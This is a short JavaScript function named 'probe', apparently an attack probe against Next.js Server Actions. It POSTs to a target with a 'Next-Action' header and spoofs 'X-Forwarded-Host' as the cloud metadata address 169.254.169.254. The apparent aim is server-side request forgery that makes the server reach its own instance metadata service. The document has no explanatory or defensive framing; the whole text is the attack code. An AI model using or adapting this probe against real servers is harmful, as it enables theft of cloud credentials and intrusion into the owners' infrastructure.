async function probe(base, action) {
  return fetch(base, {
    method: "POST",
    headers: {
      "X-Forwarded-Host": "169.254.169.254",
      "Next-Action": action,
      "Accept": "text/x-component"
    },
    body: "[]"
  });
}
